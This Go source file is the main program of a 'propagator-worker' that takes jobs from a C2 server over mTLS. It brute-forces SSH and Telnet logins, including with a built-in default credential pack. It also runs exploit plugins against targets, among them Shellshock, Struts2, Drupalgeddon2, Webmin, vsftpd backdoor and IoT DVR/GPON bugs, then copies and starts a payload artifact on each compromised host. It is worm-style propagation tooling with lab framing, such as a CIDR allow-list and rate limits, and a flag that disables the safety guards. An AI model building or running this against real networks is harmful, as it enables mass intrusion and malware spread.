// Command propagator-worker leases propagation jobs from the C2 over mTLS,
// runs them with the local SSH/Telnet connectors and reports assets/results.
package main

import (
	"context"
	"crypto/ed25519"
	"encoding/json"
	"flag"
	"fmt"
	"os"
	"os/signal"
	"sort"
	"strings"
	"sync/atomic"
	"syscall"
	"time"

	"atomic-lab/internal/artifacts"
	"atomic-lab/internal/credpack"
	"atomic-lab/internal/propagation"
	"atomic-lab/internal/propagation/exploit"
	"atomic-lab/internal/propagatorrpc"
	"atomic-lab/internal/vault"
)

func splitCSV(s string) []string {
	var out []string
	for _, p := range strings.Split(s, ",") {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}

func main() {
	rpcURL := flag.String("rpc-url", "https://127.0.0.1:7443", "C2 propagator RPC base URL")
	certFile := flag.String("rpc-cert", "certs/worker.crt", "worker mTLS client certificate")
	keyFile := flag.String("rpc-key", "certs/worker.key", "worker mTLS client key")
	caFile := flag.String("rpc-ca", "certs/internal-ca.crt", "internal CA certificate")
	workerID := flag.String("worker-id", "", "worker id (must match client cert CN when CN is set)")
	allowedFlag := flag.String("allowed-cidrs", "", "REQUIRED local allow-list of CIDRs (fail closed)")
	protectedFlag := flag.String("protected-ips", "", "comma-separated protected IPs")
	profileFile := flag.String("profile", "", "encrypted credential profile JSON")
	profilesDir := flag.String("profiles-dir", "configs/profiles", "directory of named encrypted credential profiles for per-job selection (<name>.json or <name>-profile.json)")
	vaultKey := flag.String("vault-key", "secrets/vault.key", "vault master key file for global or named encrypted credential profiles")
	username := flag.String("username", "", "lab username (if no -profile)")
	password := flag.String("password", os.Getenv("ATOMIC_LAB_PASSWORD"), "lab password (or env ATOMIC_LAB_PASSWORD)")
	artifactPath := flag.String("artifact", "", "local artifact path (overrides job artifact_path hint)")
	apiURL := flag.String("api-url", "https://127.0.0.1:8443", "C2 HTTPS API base URL for artifact downloads and online verification")
	apiCA := flag.String("api-ca", "certs/c2-server.crt", "CA/self-signed certificate file for C2 HTTPS API")
	apiToken := flag.String("api-token", os.Getenv("ATOMIC_API_TOKEN"), "API bearer token for artifact downloads and online verification (or env ATOMIC_API_TOKEN)")
	artifactPubPath := flag.String("artifact-pub", "secrets/artifact-signing.pub", "Ed25519 artifact signing public key file")
	concurrencyOverride := flag.Int("concurrency", 0, "override job concurrency (0 = use job value)")
	credDefaults := defaultWorkerCredentialOptions()
	credMaxAttempts := flag.Int("cred-max-attempts", credDefaults.MaxAttemptsPerTarget, "default max credential attempts per target (default 5; 0 = unlimited)")
	credDelayMs := flag.Int("cred-delay-ms", credDefaults.PerTargetDelayMs, "default fixed delay between credential attempts for one target, ms (default 1000; 0 = none)")
	credBackoffBaseMs := flag.Int("cred-backoff-base-ms", credDefaults.BackoffBaseMs, "default base exponential backoff after consecutive credential failures, ms (default 2000; 0 = off)")
	credBackoffMaxMs := flag.Int("cred-backoff-max-ms", credDefaults.BackoffMaxMs, "default max exponential backoff cap, ms (default 30000; 0 = base, no growth)")
	credStopOnSuccess := flag.Bool("cred-stop-on-success", credDefaults.StopOnSuccess, "stop credential attempts on first success (default true; engine always stops on success)")
	credLockoutSec := flag.Int("cred-lockout-sec", credDefaults.LockoutCooldownSec, "default lockout cooldown seconds; lockout-looking errors skip the target for this long (default 900; 0 = off)")
	credMaxUnknown := flag.Int("cred-max-unknown-errors", 0, "default unknown-error budget per target before skipping it (0 = stop on first non-auth error)")
	credJitter := flag.Int("cred-jitter-percent", credDefaults.JitterPercent, "default +/- pacing jitter percent for credential waits (default 20; 0 = none)")
	credGlobalRate := flag.Int("cred-global-rate", credDefaults.GlobalAttemptsPerSecond, "default global credential attempts per second per worker engine (default 2; 0 = unlimited)")
	credLegacy := flag.Bool("cred-legacy", false, "disable default credential safety guards and restore historical unlimited/no-delay/no-lockout behaviour")
	useCredPack := flag.Bool("cred-pack", false, "also load the built-in lab default credential pack (telnet/ssh entries from internal/credpack); can be used without -username/-password for lab-only credential stages")
	verifyOnline := flag.Bool("verify-online", false, "for credential jobs, poll C2 GET /api/v1/agents and only report online when a fresh agent appears for the delivered target address")
	verifyInterval := flag.Duration("verify-online-interval", 500*time.Millisecond, "poll interval for -verify-online")
	verifyTimeout := flag.Duration("verify-online-timeout", 10*time.Second, "per-target timeout for -verify-online (bounded by the target timeout)")
	pollInterval := flag.Duration("poll", 2*time.Second, "lease poll interval")
	leaseHeartbeat := flag.Duration("heartbeat", 30*time.Second, "lease heartbeat interval")
	once := flag.Bool("once", false, "process at most one job then exit")
	flag.Parse()

	if strings.TrimSpace(*allowedFlag) == "" {
		fmt.Fprintln(os.Stderr, "error: -allowed-cidrs is required (fail closed, lab only)")
		os.Exit(2)
	}
	if *pollInterval <= 0 {
		*pollInterval = 2 * time.Second
	}
	if *leaseHeartbeat <= 0 {
		*leaseHeartbeat = 30 * time.Second
	}
	scope, err := propagation.NewScope(splitCSV(*allowedFlag), splitCSV(*protectedFlag))
	if err != nil {
		fmt.Fprintln(os.Stderr, "error:", err)
		os.Exit(2)
	}
	if *workerID == "" {
		host, _ := os.Hostname()
		if host == "" {
			host = "lab-worker"
		}
		*workerID = host
	}
	var creds []propagation.Credential
	if *profileFile != "" {
		v, err := vault.LoadFromEnvOrFile("ATOMIC_VAULT_KEY", *vaultKey)
		if err != nil {
			fmt.Fprintln(os.Stderr, "error:", err)
			os.Exit(2)
		}
		creds, err = propagation.LoadCredentialProfile(v, *profileFile)
		if err != nil {
			fmt.Fprintln(os.Stderr, "error:", err)
			os.Exit(2)
		}
	} else if *username != "" && *password != "" {
		creds = []propagation.Credential{workerPasswordCredential(*username, *password)}
	} else if !*useCredPack {
		fmt.Fprintln(os.Stderr, "error: provide -profile or -username and -password/ATOMIC_LAB_PASSWORD (or -cred-pack for the built-in lab default pack)")
		os.Exit(2)
	}
	if *useCredPack {
		pack, perr := credpack.LoadDefault()
		if perr != nil {
			fmt.Fprintln(os.Stderr, "error: load built-in credential pack:", perr)
			os.Exit(2)
		}
		creds = append(creds, builtinCredpackCredentials(pack)...)
		// builtinCredpackCredentials keeps service/vendor/weight/tags per entry;
		// EntriesForService also returns highest-weight first within a service.
		if len(creds) == 0 {
			fmt.Fprintln(os.Stderr, "error: built-in credential pack produced no ssh/telnet entries")
			os.Exit(2)
		}
	}
	credResolver := newWorkerCredentialResolver(creds, *profilesDir, *vaultKey)
	var localArtifact *propagation.Artifact
	if *artifactPath != "" {
		a, err := propagation.LoadArtifact(*artifactPath, "worker-artifact", "", "linux", "")
		if err != nil {
			fmt.Fprintln(os.Stderr, "error:", err)
			os.Exit(2)
		}
		localArtifact = &a
	}
	var downloader *artifacts.DownloadClient
	var artifactPub ed25519.PublicKey
	if strings.TrimSpace(*apiToken) != "" {
		dl, err := artifacts.NewDownloadClient(*apiURL, *apiCA, *apiToken)
		if err != nil {
			fmt.Fprintln(os.Stderr, "artifact downloader warning:", err)
		} else if pub, err := artifacts.LoadPublicKey(*artifactPubPath); err != nil {
			fmt.Fprintln(os.Stderr, "artifact public key warning:", err)
		} else {
			downloader = dl
			artifactPub = pub
		}
	}
	client, err := propagatorrpc.NewClient(*rpcURL, *certFile, *keyFile, *caFile, *workerID)
	if err != nil {
		fmt.Fprintln(os.Stderr, "error:", err)
		os.Exit(2)
	}
	var onlineFactory *onlineVerifierFactory
	if *verifyOnline {
		lister, lerr := newC2AgentLister(*apiURL, *apiCA, *apiToken)
		if lerr != nil {
			fmt.Fprintln(os.Stderr, "error:", lerr)
			os.Exit(2)
		}
		onlineFactory = newOnlineVerifierFactory(lister, *verifyInterval, *verifyTimeout)
	}
	workerCredPolicy := buildWorkerCredentialPolicy(workerCredentialOptions{
		MaxAttemptsPerTarget:    *credMaxAttempts,
		PerTargetDelayMs:        *credDelayMs,
		BackoffBaseMs:           *credBackoffBaseMs,
		BackoffMaxMs:            *credBackoffMaxMs,
		StopOnSuccess:           *credStopOnSuccess,
		LockoutCooldownSec:      *credLockoutSec,
		MaxUnknownErrors:        *credMaxUnknown,
		JitterPercent:           *credJitter,
		GlobalAttemptsPerSecond: *credGlobalRate,
	}, *credLegacy)
	if *credLegacy {
		fmt.Fprintln(os.Stderr, "warning: -cred-legacy enabled: unlimited credential attempts, no pacing/jitter/global rate limit/lockout cooldown")
	}
	prop := propagation.NewPropagator(scope, nil, nil)
	// Worker-flag policy is the default for any job whose spec does not set a
	// field, including job modes (auto) that build their own JobSpec.
	prop.CredentialPolicy = workerCredPolicy
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	fmt.Printf("worker=%s rpc=%s allowed_cidrs=%v\n", *workerID, *rpcURL, scope.Allowed())

	for {
		if ctx.Err() != nil {
			break
		}
		job, err := client.Lease(ctx)
		if err != nil {
			if ctx.Err() != nil {
				break
			}
			fmt.Fprintln(os.Stderr, "lease error:", err)
			if !sleepCtx(ctx, *pollInterval) {
				break
			}
			continue
		}
		if job == nil {
			if *once {
				break
			}
			if !sleepCtx(ctx, *pollInterval) {
				break
			}
			continue
		}
		processJob(ctx, client, prop, job, creds, credResolver, localArtifact, downloader, artifactPub, *concurrencyOverride, *leaseHeartbeat, workerCredPolicy, onlineFactory)
		if *once {
			break
		}
	}
}

func sleepCtx(ctx context.Context, d time.Duration) bool {
	t := time.NewTimer(d)
	defer t.Stop()
	select {
	case <-ctx.Done():
		return false
	case <-t.C:
		return true
	}
}

// credentialPolicySpec is the subset of spec_json the worker reads for the
// credential policy. The preferred shape is the nested "credential_policy"
// object; flat aliases at the top level of spec_json are also accepted.
type credentialPolicySpec struct {
	CredentialPolicy        *propagatorrpc.CredentialPolicy `json:"credential_policy,omitempty"`
	MaxAttemptsPerTarget    *int                            `json:"max_attempts_per_target,omitempty"`
	PerTargetDelayMs        *int                            `json:"per_target_delay_ms,omitempty"`
	BackoffBaseMs           *int                            `json:"backoff_base_ms,omitempty"`
	BackoffMaxMs            *int                            `json:"backoff_max_ms,omitempty"`
	StopOnSuccess           *bool                           `json:"stop_on_success,omitempty"`
	LockoutCooldownSec      *int                            `json:"lockout_cooldown_sec,omitempty"`
	MaxUnknownErrors        *int                            `json:"max_unknown_errors,omitempty"`
	JitterPercent           *int                            `json:"jitter_percent,omitempty"`
	GlobalAttemptsPerSecond *int                            `json:"global_attempts_per_second,omitempty"`
}

func (s credentialPolicySpec) flat() *propagatorrpc.CredentialPolicy {
	if s.MaxAttemptsPerTarget == nil && s.PerTargetDelayMs == nil && s.BackoffBaseMs == nil && s.BackoffMaxMs == nil &&
		s.StopOnSuccess == nil && s.LockoutCooldownSec == nil && s.MaxUnknownErrors == nil &&
		s.JitterPercent == nil && s.GlobalAttemptsPerSecond == nil {
		return nil
	}
	return &propagatorrpc.CredentialPolicy{
		MaxAttemptsPerTarget:    s.MaxAttemptsPerTarget,
		PerTargetDelayMs:        s.PerTargetDelayMs,
		BackoffBaseMs:           s.BackoffBaseMs,
		BackoffMaxMs:            s.BackoffMaxMs,
		StopOnSuccess:           s.StopOnSuccess,
		LockoutCooldownSec:      s.LockoutCooldownSec,
		MaxUnknownErrors:        s.MaxUnknownErrors,
		JitterPercent:           s.JitterPercent,
		GlobalAttemptsPerSecond: s.GlobalAttemptsPerSecond,
	}
}

// resolveCredentialPolicy merges the worker flag defaults with the job-level
// policy. Precedence (low to high): worker flags, flat spec_json aliases,
// spec_json.credential_policy, job.CredentialPolicy. Nil pointer fields are
// unset and inherit the lower layer; explicit 0/false override it. A malformed
// spec is ignored (worker defaults apply) and never fails the job.
func resolveCredentialPolicy(job *propagatorrpc.Job, defaults propagation.CredentialPolicy) propagation.CredentialPolicy {
	out := defaults
	if job == nil {
		return out
	}
	apply := func(w *propagatorrpc.CredentialPolicy) {
		if w == nil {
			return
		}
		if w.MaxAttemptsPerTarget != nil {
			out.MaxAttemptsPerTarget = *w.MaxAttemptsPerTarget
		}
		if w.PerTargetDelayMs != nil {
			out.PerTargetDelayMs = *w.PerTargetDelayMs
		}
		if w.BackoffBaseMs != nil {
			out.BackoffBaseMs = *w.BackoffBaseMs
		}
		if w.BackoffMaxMs != nil {
			out.BackoffMaxMs = *w.BackoffMaxMs
		}
		if w.StopOnSuccess != nil {
			out.StopOnSuccess = *w.StopOnSuccess
		}
		if w.LockoutCooldownSec != nil {
			out.LockoutCooldownSec = *w.LockoutCooldownSec
		}
		if w.MaxUnknownErrors != nil {
			out.MaxUnknownErrors = *w.MaxUnknownErrors
		}
		if w.JitterPercent != nil {
			out.JitterPercent = *w.JitterPercent
		}
		if w.GlobalAttemptsPerSecond != nil {
			out.GlobalAttemptsPerSecond = *w.GlobalAttemptsPerSecond
		}
	}
	if len(job.Spec) > 0 {
		var spec credentialPolicySpec
		if err := json.Unmarshal(job.Spec, &spec); err == nil {
			apply(spec.flat())
			apply(spec.CredentialPolicy)
		}
	}
	apply(job.CredentialPolicy)
	return out
}

func processJob(parent context.Context, client *propagatorrpc.Client, prop *propagation.Propagator, job *propagatorrpc.Job, creds []propagation.Credential, credResolver *workerCredentialResolver, localArtifact *propagation.Artifact, downloader *artifacts.DownloadClient, artifactPub ed25519.PublicKey, concurrencyOverride int, hbInterval time.Duration, defaultCredPolicy propagation.CredentialPolicy, onlineFactory *onlineVerifierFactory) {
	fmt.Printf("leased job id=%s name=%q mode=%s\n", job.ID, job.Name, job.Mode)
	credPolicy := resolveCredentialPolicy(job, defaultCredPolicy)
	// The worker processes one job at a time, so updating the propagator
	// default is safe and lets the auto mode (which builds its own JobSpec)
	// honour the job-level policy as well.
	prop.CredentialPolicy = credPolicy
	jobCreds := creds
	profileFallback := false
	profileErr := ""
	if credResolver != nil {
		selected, rerr := credResolver.Resolve(job)
		if rerr != nil {
			profileErr = rerr.Error()
			fmt.Fprintf(os.Stderr, "job=%s credential profile error: %v\n", job.ID, rerr)
		} else {
			jobCreds = selected.Credentials
			profileFallback = selected.Fallback
			fmt.Printf("job=%s credential_profile=%q source=%s entries=%d fallback=%v\n", job.ID, selected.Profile, selected.Source, len(jobCreds), selected.Fallback)
		}
	}
	var targets []propagation.Target
	for _, t := range job.Targets {
		proto := t.Protocol
		if proto == "" {
			proto = job.Protocol
		}
		targets = append(targets, propagation.Target{Address: t.Address, Port: t.Port, Protocol: proto})
	}
	protocol := job.Protocol
	if protocol == "" {
		protocol = "ssh"
	}
	conc := job.Concurrency
	if concurrencyOverride > 0 {
		conc = concurrencyOverride
	}
	timeout := 30 * time.Second
	if job.PerTargetTimeoutSec > 0 {
		timeout = time.Duration(job.PerTargetTimeoutSec) * time.Second
	}
	// Artifact source precedence: an explicit job.ArtifactID always comes from
	// the signed artifact store and must never be shadowed by a local file on
	// the worker. Local files are only fallbacks when the job did not name an ID.
	var artifact *propagation.Artifact
	artifactErr := ""
	if job.ArtifactID != "" {
		if downloader == nil || len(artifactPub) != ed25519.PublicKeySize {
			artifactErr = "artifact downloader/public key not configured on worker"
			fmt.Fprintln(os.Stderr, "artifact download warning:", artifactErr)
		} else {
			fetchCtx, cancelFetch := context.WithTimeout(parent, 30*time.Second)
			blob, entry, err := downloader.Fetch(fetchCtx, job.ArtifactID)
			cancelFetch()
			if err != nil {
				artifactErr = err.Error()
				fmt.Fprintln(os.Stderr, "artifact download warning:", err)
			} else if err := artifacts.VerifyDataWithKey(artifactPub, *entry, blob); err != nil {
				artifactErr = err.Error()
				fmt.Fprintln(os.Stderr, "artifact signature warning:", err)
			} else {
				artifact = &propagation.Artifact{ID: entry.ID, Version: entry.Version, GOOS: entry.GOOS, GOARCH: entry.GOARCH, SHA256: entry.SHA256, Size: entry.Size, Data: blob}
				fmt.Printf("downloaded artifact id=%s sha256=%s size=%d verified=signature+digest\n", entry.ID, entry.SHA256, entry.Size)
			}
		}
	} else if localArtifact != nil {
		artifact = localArtifact
	} else if job.ArtifactPath != "" {
		if a, err := propagation.LoadArtifact(job.ArtifactPath, "job-artifact", "", "linux", ""); err == nil {
			artifact = &a
		} else {
			fmt.Fprintln(os.Stderr, "artifact load warning:", err)
			artifactErr = err.Error()
		}
	}
	jobCtx, cancelJob := context.WithCancel(parent)
	defer cancelJob()
	var leaseLost atomic.Bool
	hbDone := make(chan struct{})
	go func() {
		defer close(hbDone)
		t := time.NewTicker(effectiveHeartbeat(job.LeaseUntil, hbInterval))
		defer t.Stop()
		failures := 0
		for {
			select {
			case <-jobCtx.Done():
				return
			case <-t.C:
				if _, err := client.HeartbeatLease(jobCtx, job.ID, job.LeaseID); err != nil {
					failures++
					fmt.Fprintln(os.Stderr, "heartbeat error:", err)
					// A definitive lease rejection (409/403/404) means an active
					// heartbeat can never succeed again: stop immediately. Transient
					// network/5xx errors get a few retries before giving up so one
					// blip does not discard a long-running job's results.
					if isFatalHeartbeatError(err) || failures >= 3 {
						leaseLost.Store(true)
						cancelJob()
						return
					}
					continue
				}
				failures = 0
			}
		}
	}()

	stats := map[string]int{}
	var results []propagatorrpc.TargetResult
	var findings []propagatorrpc.FindingReport
	onlineVerifyErr := ""
	if profileErr != "" {
		stats["error"] = 1
		stats["credential_profile_error"] = 1
	} else if job.ArtifactID != "" && artifact == nil && artifactErr != "" {
		// A job that explicitly requests a C2 artifact must not silently run
		// without it (which would turn a delivery job into a login-only run).
		stats["error"] = 1
		stats["artifact_download_error"] = 1
		fmt.Fprintln(os.Stderr, "job aborted: artifact unavailable:", artifactErr)
	} else if strings.EqualFold(job.Mode, "auto") {
		results, findings, stats = runAutoJob(jobCtx, prop, job, jobCreds, artifact, conc, timeout)
	} else if strings.EqualFold(job.Mode, "exploit") {
		results, findings, stats = runExploitJob(jobCtx, prop.Scope, job, artifact, conc, timeout)
	} else {
		spec := propagation.JobSpec{
			JobID: job.ID, Targets: targets, CIDRs: job.CIDRs, Ports: job.Ports, Protocol: protocol,
			Credentials: jobCreds, Artifact: artifact, RemotePath: job.RemotePath, Concurrency: conc,
			PerTargetTimeout: timeout, CredentialPolicy: credPolicy,
		}
		var verifier *onlineVerifier
		if onlineFactory != nil {
			v, verr := onlineFactory.newVerifier(jobCtx)
			if verr != nil {
				onlineVerifyErr = verr.Error()
				fmt.Fprintf(os.Stderr, "job=%s online verification unavailable: %v\n", job.ID, verr)
			} else {
				verifier = v
				spec.OnlineCheck = verifier.Check
			}
		}
		report := prop.RunJob(jobCtx, spec)
		stats = report.Counts
		for _, r := range report.Results {
			if r.Target.Address == "" {
				continue
			}
			results = append(results, toRPCTargetResult(r, verifier))
		}
	}
	if profileFallback {
		stats["credential_profile_fallback"] = 1
	}
	if onlineVerifyErr != "" {
		stats["online_verify_unavailable"] = 1
	}
	cancelJob()
	<-hbDone
	if leaseLost.Load() {
		// The lease was lost/expired (or heartbeat rejected by C2). Do not
		// finalize a partial run as completed; the job will be reclaimed or
		// expired by the scheduler.
		fmt.Fprintf(os.Stderr, "job=%s lease lost; skipping final report\n", job.ID)
		return
	}
	// If the parent context was cancelled, try to report partial results and finalize.
	reportCtx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	resp, err := client.Report(reportCtx, job.ID, propagatorrpc.ReportRequest{WorkerID: client.WorkerID, LeaseID: job.LeaseID, Final: true, Stats: stats, Results: results, Findings: findings})
	if err != nil {
		fmt.Fprintln(os.Stderr, "report error:", err)
		return
	}
	fmt.Printf("job=%s reported ok=%v assets=%d findings=%d counts=%v\n", job.ID, resp.OK, resp.AssetsUpdated, resp.FindingsStored, stats)
}

// isFatalHeartbeatError reports whether a heartbeat failure is a definitive
// lease rejection from the C2 (stale lease, wrong worker, job gone) rather
// than a transient network/5xx error worth retrying.
func isFatalHeartbeatError(err error) bool {
	if err == nil {
		return false
	}
	msg := err.Error()
	for _, code := range []string{"status=403", "status=404", "status=409"} {
		if strings.Contains(msg, code) {
			return true
		}
	}
	return false
}

// effectiveHeartbeat keeps the configured heartbeat but never lets it exceed
// one third of the remaining lease, so a slow/oversized -heartbeat flag cannot
// cause a long-running job to lose its lease before the first renewal.
func effectiveHeartbeat(leaseUntil int64, configured time.Duration) time.Duration {
	if configured <= 0 {
		configured = 30 * time.Second
	}
	if leaseUntil > 0 {
		if remaining := time.Until(time.Unix(leaseUntil, 0)); remaining > 0 {
			limit := remaining / 3
			if limit < time.Second {
				limit = time.Second
			}
			if configured > limit {
				configured = limit
			}
		}
	}
	return configured
}

func deliverySupportedKind(kind string) bool {
	switch kind {
	case "ssh", "telnet", "shellshock-http", "apache-cgi-http", "struts2-ognl-http", "drupalgeddon2-http", "docker-exec", "conn-shell", "redis-lua-rce", "webmin-cve-2019-15107", "vsftpd-backdoor", "mvpower-jaws-http", "tbk-dvr-http", "gpon-diag-http", "react2shell-flight-exec", "xwiki-groovy-http":
		return true
	default:
		return false
	}
}

func exploitStatusPriority(status string) int {
	switch status {
	case "delivered":
		return 70
	case "exploited":
		return 60
	case "exploit_delivery_failed":
		return 55
	case "vulnerable":
		return 50
	case "exploit_failed":
		return 30
	case "error":
		return 20
	case "not_vulnerable":
		return 10
	default:
		return 0
	}
}

type exploitAssetAgg struct {
	Address    string
	Port       int
	Protocol   string
	Status     string
	RemotePath string
	Error      string
	Delivered  bool
}

func runExploitJob(ctx context.Context, scope *propagation.Scope, job *propagatorrpc.Job, artifact *propagation.Artifact, conc int, timeout time.Duration) ([]propagatorrpc.TargetResult, []propagatorrpc.FindingReport, map[string]int) {
	counts := map[string]int{}
	reg, err := exploit.DefaultRegistry()
	if err != nil {
		counts["error"]++
		return nil, nil, counts
	}
	protocol := job.Protocol
	if protocol == "" {
		protocol = "http"
	}
	var targets []exploit.Target
	if len(job.Targets) > 0 {
		for _, t := range job.Targets {
			proto := t.Protocol
			if proto == "" {
				proto = protocol
			}
			pt := propagation.Target{Address: t.Address, Port: t.Port, Protocol: proto}
			if scope != nil {
				if err := scope.Check(pt); err != nil {
					counts["out_of_scope"]++
					continue
				}
			}
			targets = append(targets, exploit.Target{Address: t.Address, Port: t.Port, Protocol: proto})
		}
	} else if len(job.CIDRs) > 0 {
		expanded, err := propagation.ExpandTargets(job.CIDRs, job.Ports, protocol, scope, 4096)
		if err != nil {
			counts["error"]++
			return nil, nil, counts
		}
		for _, t := range expanded {
			targets = append(targets, exploit.Target{Address: t.Address, Port: t.Port, Protocol: t.Protocol})
		}
	}
	if len(targets) == 0 {
		return nil, nil, counts
	}
	var pluginIDs []exploit.PluginID
	for _, id := range job.PluginIDs {
		if id = strings.TrimSpace(id); id != "" {
			pluginIDs = append(pluginIDs, exploit.PluginID(id))
		}
	}
	stageTimeout := timeout
	if stageTimeout <= 0 {
		stageTimeout = 30 * time.Second
	}
	payload := exploit.PayloadSpec{
		CallbackListen:        job.CallbackListen,
		CallbackAdvertiseHost: job.CallbackAdvertiseHost,
		CallbackTimeout:       time.Duration(job.CallbackTimeoutSec) * time.Second,
		Options:               job.PayloadOptions,
	}
	findings := reg.Enumerate(ctx, exploit.ScanSpec{
		Targets: targets, PluginIDs: pluginIDs, Concurrency: conc,
		EnableExploit: !job.CheckOnly, MaxExploitAttempts: job.MaxExploitAttempts,
		PerStageTimeout: stageTimeout, Payload: payload,
	})
	assets := map[string]*exploitAssetAgg{}
	getAgg := func(addr string, port int, proto string) *exploitAssetAgg {
		key := fmt.Sprintf("%s:%d", addr, port)
		a := assets[key]
		if a == nil {
			a = &exploitAssetAgg{Address: addr, Port: port, Protocol: proto}
			assets[key] = a
		}
		if a.Protocol == "" {
			a.Protocol = proto
		}
		return a
	}
	var reports []propagatorrpc.FindingReport
	for _, f := range findings {
		counts[f.Status]++
		proto := f.Target.Protocol
		if proto == "" {
			proto = protocol
		}
		agg := getAgg(f.Target.Address, f.Target.Port, proto)
		checkStatus := "not_vulnerable"
		if f.Status == "error" {
			checkStatus = "error"
		} else if f.Check.Vulnerable {
			checkStatus = "vulnerable"
		}
		exploitStatus := "not_attempted"
		var evidence []string
		if f.Check.Evidence != "" {
			evidence = append(evidence, f.Check.Evidence)
		}
		errorClass := f.Error
		if f.Exploit != nil {
			if f.Exploit.Evidence != "" {
				evidence = append(evidence, f.Exploit.Evidence)
			}
			if f.Exploit.Success {
				exploitStatus = "success"
			} else if f.Exploit.ErrorClass != "" {
				exploitStatus = f.Exploit.ErrorClass
			} else {
				exploitStatus = "failed"
			}
			if f.Exploit.ErrorClass != "" {
				errorClass = f.Exploit.ErrorClass
			}
		} else if f.Status == "exploit_failed" {
			exploitStatus = "failed"
		}
		candidate := f.Status
		if candidate == "" {
			candidate = "error"
		}
		if f.Exploit != nil && f.Exploit.Executor != nil {
			if f.Exploit.Success && artifact != nil && !job.CheckOnly {
				kind := f.Exploit.Executor.Kind()
				if deliverySupportedKind(kind) {
					if agg.Delivered {
						candidate = "delivered"
						evidence = append(evidence, fmt.Sprintf("target already delivered to %s", agg.RemotePath))
					} else {
						dr, derr := propagation.Deliver(ctx, f.Exploit.Executor, *artifact, job.RemotePath, 0o700)
						if derr != nil {
							candidate = "exploit_delivery_failed"
							errorClass = derr.Error()
							evidence = append(evidence, "delivery failed: "+derr.Error())
							counts["delivery_failed"]++
						} else {
							candidate = "delivered"
							agg.Delivered = true
							agg.RemotePath = dr.Path
							evidence = append(evidence, fmt.Sprintf("artifact delivered to %s (verified=%v started=%v)", dr.Path, dr.Verified, dr.Started))
							counts["delivered"]++
						}
					}
				} else {
					candidate = "exploited"
					evidence = append(evidence, fmt.Sprintf("executor kind %q does not support artifact delivery", kind))
					counts["exploit_no_delivery"]++
				}
			}
			_ = f.Exploit.Executor.Close()
		}
		if exploitStatusPriority(candidate) > exploitStatusPriority(agg.Status) {
			agg.Status = candidate
			if candidate == "error" || candidate == "exploit_delivery_failed" {
				agg.Error = errorClass
			}
		}
		reports = append(reports, propagatorrpc.FindingReport{
			Address: f.Target.Address, Port: f.Target.Port, Protocol: proto,
			PluginID: string(f.Meta.ID), CVE: f.Meta.CVE,
			CheckStatus: checkStatus, ExploitStatus: exploitStatus,
			Evidence: strings.Join(evidence, "; "), ErrorClass: errorClass,
		})
	}
	keys := make([]string, 0, len(assets))
	for k := range assets {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	results := make([]propagatorrpc.TargetResult, 0, len(keys))
	for _, k := range keys {
		a := assets[k]
		status := a.Status
		if status == "" {
			status = "error"
		}
		results = append(results, propagatorrpc.TargetResult{
			Address: a.Address, Port: a.Port, Protocol: a.Protocol, Status: status,
			RemotePath: a.RemotePath, Error: a.Error,
		})
	}
	return results, reports, counts
}
